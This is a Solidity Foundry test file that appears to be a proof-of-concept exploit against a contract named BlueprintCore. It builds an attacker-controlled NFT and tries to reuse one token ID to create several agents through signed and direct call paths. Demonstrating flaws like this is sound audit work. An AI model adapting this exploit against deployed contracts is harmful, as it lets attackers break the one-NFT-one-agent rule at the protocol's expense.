// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract ReentrantNFT_9112_L03_r1 is IERC721 {
    BlueprintCore public blueprint;
    address public attacker;
    uint256 public targetTokenId;
    bytes32 public targetProjectId;
    bool public reentered;
    mapping(uint256 => address) private _owners;

    constructor(address bp, address atk) {
        blueprint = BlueprintCore(bp);
        attacker = atk;
    }

    function mint(address to, uint256 tokenId) external {
        _owners[tokenId] = to;
    }

    function ownerOf(uint256 tokenId) public view override returns (address) {
        // try to re-enter the direct NFT path from the ownership check
        // (static context: this will revert if attempted, so guarded)
        return _owners[tokenId];
    }

    function tryReenter(bytes32 projectId, uint256 tokenId) external returns (bool) {
        // attacker-controlled callback simulation: re-enter direct path with same tokenId
        targetProjectId = projectId;
        targetTokenId = tokenId;
        try blueprint.createAgentWithNFT(projectId, "inner-proposal", address(0), "https://x.io", tokenId) {
            reentered = true;
            return true;
        } catch {
            return false;
        }
    }

    function balanceOf(address) public pure override returns (uint256) {
        return 0;
    }
    function transferFrom(address, address, uint256) public override {}
    function approve(address, uint256) public override {}
    function getApproved(uint256) public pure override returns (address) {
        return address(0);
    }
    function setApprovalForAll(address, bool) public override {}
    function isApprovedForAll(address, address) public pure override returns (bool) {
        return false;
    }
    function safeTransferFrom(address, address, uint256, bytes calldata) public override {}
    function safeTransferFrom(address, address, uint256) public override {}
    function supportsInterface(bytes4) public pure override returns (bool) {
        return false;
    }
}

contract Exploit_9112_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        // attacker deploys malicious NFT and mints tokenId 1 to itself
        vm.startPrank(attacker);
        ReentrantNFT_9112_L03_r1 evilNft = new ReentrantNFT_9112_L03_r1(address(blueprint), attacker);
        evilNft.mint(attacker, 1);
        vm.stopPrank();

        // admin configures it as the protocol NFT contract
        blueprint.setNFTContractAddress(address(evilNft));

        // attacker signs a createAgentWithSigWithNFT request for tokenId 1
        bytes32 pid = keccak256("attacker-project");
        string memory proposal = "base64-proposal";
        string memory url = "https://x.io";
        (bytes memory sig, address signer) = generateSignature(pid, proposal, url);
        assertEq(signer, attacker, "signer mismatch");

        // relayer submits the signed request (outer signature path)
        vm.prank(address(0xBEEF));
        bytes32 reqOuter = blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 1);
        assertTrue(reqOuter != 0, "outer request failed");

        // nftTokenIdMap[1] should now be Pickup; attacker re-enters direct path
        vm.startPrank(attacker);
        // 1) via the malicious NFT callback simulation
        bool viaCallback = evilNft.tryReenter(pid, 1);
        // 2) direct call with the same tokenId
        bool directOk;
        try blueprint.createAgentWithNFT(pid, "second-proposal", address(0), url, 1) {
            directOk = true;
        } catch {
            directOk = false;
        }
        vm.stopPrank();

        // HARMFUL OUTCOME: one NFT used to create multiple agents
        assertTrue(viaCallback || directOk, "one-NFT-one-agent invariant held; no reentrancy bypass");
    }
}
